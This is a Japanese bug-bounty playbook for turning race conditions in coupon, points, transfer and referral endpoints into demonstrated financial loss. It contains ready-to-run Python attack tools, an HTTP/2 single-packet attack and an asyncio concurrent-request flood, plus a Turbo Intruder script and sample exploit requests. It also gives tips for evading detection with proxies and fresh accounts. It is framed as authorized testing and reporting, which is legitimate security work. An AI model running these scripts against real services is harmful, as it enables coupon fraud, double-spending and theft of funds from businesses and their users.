# 攻撃チェーン: レースコンディション → 金銭的損害

レースコンディション (TOCTOU: Time-of-Check-Time-of-Use) を発見し、
自動化によって金銭的損害のインパクトを実証するチェーン。
HTTP/2 single-packet attack により、タイミングの制約なしに確実にレースウィンドウを突ける。

---

## チェーン概要

```
Step 1: レースコンディション発見
    │  (クーポン, 残高, ポイント, 報酬)
    ▼
Step 2: 自動化
    │  (HTTP/2 single-packet / asyncio 並列)
    ▼
Step 3: 金銭的インパクトの実証
    │  (N円/ドルの損失を具体的に計算)
    ▼
Step 4: スケーラビリティの証明
       (無制限に悪用可能 / 検出困難)
```

**単体の評価**: レースコンディション自体は P2-P3 (medium-high)
**チェーンの評価**: 金銭的損害が証明できれば P1 (critical)

---

## Step 1: レースコンディション発見

### パターン 1A: クーポン/プロモーションコードの二重適用

```http
# 正常フロー
POST /api/cart/apply-coupon HTTP/1.1
Host: target.com
Authorization: Bearer <token>
Content-Type: application/json

{"code": "SAVE50"}

# レスポンス: {"discount": 50, "total": 50, "original": 100}

# 脆弱なフロー:
# 1. サーバーがクーポンの使用状態をチェック (Time-of-Check)
# 2. サーバーが割引を適用 (Time-of-Use)
# 3. チェックと適用の間にレースウィンドウが存在
# → 同時に10リクエスト送信 → 10回割引適用
```

### パターン 1B: 残高/ポイントの二重消費

```http
# 1000ポイントを持つアカウントで 500ポイントの商品を購入
POST /api/purchases HTTP/1.1
Content-Type: application/json

{"product_id": "PROD-001", "payment_method": "points", "amount": 500}

# 同時に2リクエスト送信:
# リクエスト1: 残高チェック → 1000 >= 500 → OK → 消費
# リクエスト2: 残高チェック → 1000 >= 500 → OK → 消費 (まだ減算されていない)
# 結果: 1000ポイントで 1000ポイント分の商品を購入 (500 × 2)
```

### パターン 1C: 送金/振込の二重実行

```http
# 1000円の残高から 800円を送金
POST /api/transfer HTTP/1.1
Content-Type: application/json

{"to_user": "user_b", "amount": 800}

# 同時に3リクエスト送信:
# 全てのリクエストが残高 1000円を読む
# 全てのリクエストが 800円の送金を実行
# 結果: 残高 1000円 → 2400円分の送金 = -1400円の残高
```

### パターン 1D: 報酬/紹介ボーナスの二重取得

```http
# 紹介ボーナスの受取
POST /api/referral/claim HTTP/1.1
Content-Type: application/json

{"referral_code": "REF-ABC123"}

# 同時に10リクエスト送信:
# 全てのリクエストが「未受取」状態を読む
# 全てのリクエストがボーナスを付与
# 結果: 10倍のボーナスを取得
```

### パターン 1E: いいね/投票の二重カウント

```http
# いいねを1回だけ許可する機能
POST /api/posts/123/like HTTP/1.1
Authorization: Bearer <token>

# 同時に100リクエスト送信:
# 「いいね済みか」のチェックと「いいねの記録」の間にレースウィンドウ
# 結果: 1ユーザーが100いいね
```

---

## Step 2: 自動化

### HTTP/2 Single-Packet Attack

HTTP/2のストリーム多重化を利用し、複数のリクエストを単一のTCPパケットに詰め込む。
これにより、ネットワーク遅延に依存しない確実なレースコンディション攻撃が可能。

```python
#!/usr/bin/env python3
"""
HTTP/2 Single-Packet Attack (レースコンディション攻撃)
PortSwigger の研究 "Smashing the state machine" に基づく

依存: pip install h2 hyper
"""

import socket
import ssl
import h2.connection
import h2.config
import h2.events

def single_packet_attack(host, port, path, headers_list, bodies_list, num_requests=10):
    """
    複数のHTTP/2リクエストを単一のTCPパケットで送信する。

    Args:
        host: ターゲットホスト
        port: ポート (通常443)
        path: リクエストパス
        headers_list: 各リクエストのヘッダーリスト
        bodies_list: 各リクエストのボディリスト
        num_requests: 同時送信するリクエスト数
    """

    # TLS接続 (ALPN: h2)
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])

    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)

    # HTTP/2 コネクション
    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # サーバーからの SETTINGS を受信
    data = sock.recv(65535)
    events = conn.receive_data(data)
    sock.sendall(conn.data_to_send())

    # 全リクエストのフレームを準備 (まだ送信しない)
    all_frames = b''

    for i in range(num_requests):
        stream_id = conn.get_next_available_stream_id()

        req_headers = [
            (':method', 'POST'),
            (':path', path),
            (':authority', host),
            (':scheme', 'https'),
            ('content-type', 'application/json'),
        ]

        # 追加ヘッダー
        if i < len(headers_list):
            for k, v in headers_list[i].items():
                req_headers.append((k.lower(), v))

        body = bodies_list[i] if i < len(bodies_list) else bodies_list[0]

        conn.send_headers(stream_id, req_headers)
        conn.send_data(stream_id, body.encode(), end_stream=True)

    # 全フレームを一度に送信 (single packet)
    sock.sendall(conn.data_to_send())

    # レスポンス受信
    responses = {}
    while len(responses) < num_requests:
        data = sock.recv(65535)
        if not data:
            break
        events = conn.receive_data(data)
        for event in events:
            if isinstance(event, h2.events.ResponseReceived):
                responses[event.stream_id] = {'headers': event.headers}
            elif isinstance(event, h2.events.DataReceived):
                if event.stream_id in responses:
                    responses[event.stream_id]['body'] = event.data.decode()
                conn.acknowledge_received_data(event.flow_controlled_length, event.stream_id)
        sock.sendall(conn.data_to_send())

    sock.close()
    return responses


# 使用例: クーポン二重適用
if __name__ == "__main__":
    host = "api.target.com"
    headers = [{"authorization": "Bearer eyJ..."} for _ in range(10)]
    bodies = ['{"code": "SAVE50"}' for _ in range(10)]

    results = single_packet_attack(
        host=host,
        port=443,
        path="/api/cart/apply-coupon",
        headers_list=headers,
        bodies_list=bodies,
        num_requests=10
    )

    success_count = sum(1 for r in results.values() if '200' in str(r.get('headers', '')))
    print(f"Success: {success_count}/{len(results)}")
```

### asyncio による並列リクエスト (HTTP/1.1 フォールバック)

```python
#!/usr/bin/env python3
"""HTTP/1.1 での並列レースコンディション攻撃"""

import asyncio
import aiohttp
import json

async def race_condition_test(url, headers, body, num_requests=20):
    """複数のリクエストを可能な限り同時に送信する"""

    # 全コルーチンが同時に開始するようにバリアを使用
    barrier = asyncio.Barrier(num_requests)
    results = []

    async def send_request(session, idx):
        await barrier.wait()  # 全コルーチンが揃うまで待機
        try:
            async with session.post(url, headers=headers, json=body) as resp:
                data = await resp.json()
                results.append({
                    "index": idx,
                    "status": resp.status,
                    "body": data
                })
        except Exception as e:
            results.append({"index": idx, "error": str(e)})

    async with aiohttp.ClientSession() as session:
        tasks = [send_request(session, i) for i in range(num_requests)]
        await asyncio.gather(*tasks)

    return results

# 使用例
async def main():
    url = "https://api.target.com/api/cart/apply-coupon"
    headers = {"Authorization": "Bearer eyJ..."}
    body = {"code": "SAVE50"}

    results = await race_condition_test(url, headers, body, num_requests=20)

    success = [r for r in results if r.get("status") == 200]
    print(f"Success: {len(success)}/{len(results)}")

    for r in success:
        print(f"  Request {r['index']}: {r.get('body', {}).get('discount', 'N/A')}")

asyncio.run(main())
```

### Turbo Intruder (Burp Suite Extension)

```python
# Turbo Intruder スクリプト
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          requestsPerConnection=20,
                          pipeline=False)

    for i in range(20):
        engine.queue(target.req, gate='race')

    engine.openGate('race')

def handleResponse(req, interesting):
    table.add(req)
```

---

## Step 3: 金銭的インパクトの実証

### インパクト計算方法

```
基本計算:
  1回の攻撃での利益 = 操作対象の金額 × (成功数 - 1)

  例: 50%割引クーポン、10回中8回成功
  1回の攻撃での追加割引 = 注文額 × 0.50 × (8 - 1) = 注文額 × 3.5
  注文額が $100 の場合: $350 の追加割引

繰り返し可能な場合:
  総損害 = 1回の利益 × 繰り返し可能回数

  例: クーポンコードが無限に発行可能
  攻撃者が100回繰り返す → $35,000 の損害

スケーラビリティ:
  - 自動化が容易 (スクリプト1つで実行可能)
  - レートリミットなし (無制限に実行可能)
  - 検出困難 (正常なリクエストと区別不可)
```

### PoC での金銭的インパクト記録

```json
{
  "vulnerability": "Race Condition in Coupon Application",
  "target": "POST /api/cart/apply-coupon",
  "poc_results": {
    "test_1": {
      "coupon_code": "SAVE50",
      "coupon_value": "50% discount",
      "simultaneous_requests": 10,
      "successful_applications": 8,
      "expected_discount": "$50 (1x)",
      "actual_discount": "$400 (8x)",
      "financial_impact_single_attack": "$350"
    },
    "test_2": {
      "coupon_code": "FREE_SHIPPING",
      "coupon_value": "$15 shipping waiver",
      "simultaneous_requests": 10,
      "successful_applications": 7,
      "expected_discount": "$15 (1x)",
      "actual_discount": "$105 (7x)",
      "financial_impact_single_attack": "$90"
    }
  },
  "scalability": {
    "repeatable": true,
    "rate_limited": false,
    "detection_mechanism": "none observed",
    "estimated_max_impact_per_day": "$35,000"
  }
}
```

---

## Step 4: スケーラビリティの証明

### スケーラビリティ分析

```markdown
## 攻撃のスケーラビリティ

### 自動化レベル
- 完全自動化可能 (Pythonスクリプト1つで実行)
- ユーザーの操作不要
- 1回の攻撃に要する時間: < 1秒

### 繰り返し可能性
- クーポンが定期的に発行される → 各クーポンで攻撃可能
- アカウントを複数作成 → アカウントごとに攻撃可能
- レートリミットなし → 制限なく繰り返し可能

### 検出困難性
- リクエスト自体は正常なクーポン適用と同一
- 同一IPからの同時リクエストのみが異常指標
- プロキシ/VPN で IP を分散すれば検出はさらに困難

### 金銭的インパクトの最大見積もり
- 1日あたり: $35,000 (100回 × $350/回)
- 1ヶ月あたり: $1,050,000
- 発見されるまでの期間: 不明 (検出機構がない場合は数ヶ月)
```

### 報告時の金銭的インパクト計算テンプレート

```markdown
## Financial Impact Assessment

### Direct Financial Loss
| Metric | Value |
|--------|-------|
| Loss per attack | $350 |
| Attacks per minute (automated) | 60 |
| Maximum hourly loss | $21,000 |
| Maximum daily loss | $504,000 |

### Assumptions
1. Attacker creates fresh accounts for each attack cycle
2. No rate limiting or detection mechanism is in place
3. Coupon system does not validate at the payment gateway level

### Risk Factors
- **Likelihood of exploitation**: High (simple attack, low skill required)
- **Business impact**: Revenue loss, coupon abuse
- **Reputation impact**: If exploit becomes public
- **Regulatory impact**: None directly, but financial fraud implications

### Recommended Severity: Critical (P1)
The combination of ease of exploitation, high financial impact,
and lack of detection makes this a critical vulnerability.
```

---

## 仮説エンジンでの活用

### チェーン候補の検出条件

以下のエンドポイントが発見された場合、レースコンディション仮説を生成:

1. **金銭操作エンドポイント**: 以下のキーワードをパスまたはパラメータに含む:
   - `coupon`, `promo`, `discount`, `credit`, `balance`, `point`, `reward`
   - `transfer`, `withdraw`, `deposit`, `purchase`, `checkout`, `payment`
   - `redeem`, `claim`, `apply`, `activate`

2. **状態変更エンドポイント** (POST/PUT/PATCH) で以下の条件を満たす:
   - 数値のインクリメント/デクリメントが推測される
   - 一意性制約が必要と推測される (1回のみ適用等)
   - 金銭的価値を持つリソースの操作

### confidence の計算

```
base_confidence:
  - 金銭操作 + POST/PUT: 0.50
  - 一意性制約あり: +0.15
  - レートリミットなし: +0.10
  - HTTP/2 対応: +0.10

# 過去の精度メトリクスで補正
final_confidence = base_confidence × (1 + calibration_adjustment)
```

### severity の評価

```
金銭的損害が証明可能 + 自動化可能:
  → Critical (P1)
  → Bounty: $5,000-$15,000

金銭的損害が証明可能 + 手動のみ:
  → High (P2)
  → Bounty: $2,000-$5,000

非金銭的な二重実行 (いいね、投票等):
  → Medium (P3)
  → Bounty: $500-$2,000

二重実行可能だが影響なし:
  → Low (P4)
  → Bounty: $100-$500
```
